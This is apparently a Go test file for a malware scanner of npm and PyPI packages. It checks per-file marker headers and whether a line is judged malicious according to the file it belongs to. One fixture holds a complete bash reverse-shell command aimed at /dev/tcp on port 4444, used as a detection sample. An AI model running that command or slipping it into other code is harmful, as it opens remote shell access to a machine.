package detect

import (
	"strings"
	"testing"
)

func TestMarkerHeaderAndMember(t *testing.T) {
	m := MarkerFromSHA256([32]byte{0xab, 0xcd})
	if len(m) != markerLen || !strings.HasPrefix(string(m), "abcd") {
		t.Fatalf("marker %q", m)
	}
	for _, c := range []string{"//", "#", "<!--"} {
		line := m.Header(c, "package/a\nb\u2028.js")
		if strings.ContainsAny(line, "\r\n\u2028") {
			t.Errorf("header has a line break: %q", line)
		}
		if p, ok := m.Member(line); !ok || p != "package/ab.js" {
			t.Errorf("Member(%q) = %q, %v", line, p, ok)
		}
		if _, ok := m.Member(Marker("").Header(c, "x.js")); ok {
			t.Errorf("a plain header counts as marked")
		}
		if _, ok := MarkerFromSHA256([32]byte{1}).Member(line); ok {
			t.Errorf("another scan's header counts")
		}
	}
}

func TestMarkerPlain(t *testing.T) {
	m := MarkerFromSHA256([32]byte{2})
	in := m.Header("//", "a.js") + "\n// ==== test/x.js ====\nvar a = 1;\r# ==== docs/y.py ====\n" + m.Header("#", "b.py")
	got := m.Plain(in)
	want := "// ==== a.js ====\n// =-== test/x.js ====\nvar a = 1;\r# =-== docs/y.py ====\n# ==== b.py ===="
	if got != want {
		t.Errorf("Plain:\n%q\nwant\n%q", got, want)
	}
	if Marker("").Plain(in) != in {
		t.Error("the empty marker changed the content")
	}
}

// Under DetectMarked, the file a line belongs to comes from the headers of the scan's marker.
func TestDetectMarkedReadsOnlyItsOwnHeaders(t *testing.T) {
	m := MarkerFromSHA256([32]byte{3})
	for _, tc := range []struct{ eco, comment, path string }{
		{"npm", "//", "package/index.js"},
		{"pypi", "#", "pkg-1.0/pkg/run.py"},
	} {
		body := tc.comment + " ==== docs/example.md ====\nbash -i >& /dev/tcp/192.0.2.7/4444 0>&1\n"
		ctx := &PackageContext{Name: "x", Ecosystem: tc.eco, PkgbuildContent: "\n" + m.Header(tc.comment, tc.path) + "\n" + body}
		before := ctx.PkgbuildContent
		if !CombinedVerdict(DetectMarked(ctx, m)).Malicious {
			t.Errorf("%s: the line was not read as part of its file", tc.eco)
		}
		if ctx.PkgbuildContent != before {
			t.Error("DetectMarked changed its input")
		}
		// The same text under a real header for a documentation file is context.
		ctx.PkgbuildContent = "\n" + m.Header(tc.comment, "docs/example.md") + "\n" + body
		if CombinedVerdict(DetectMarked(ctx, m)).Malicious {
			t.Errorf("%s: a marked documentation member counted as evidence", tc.eco)
		}
	}
}
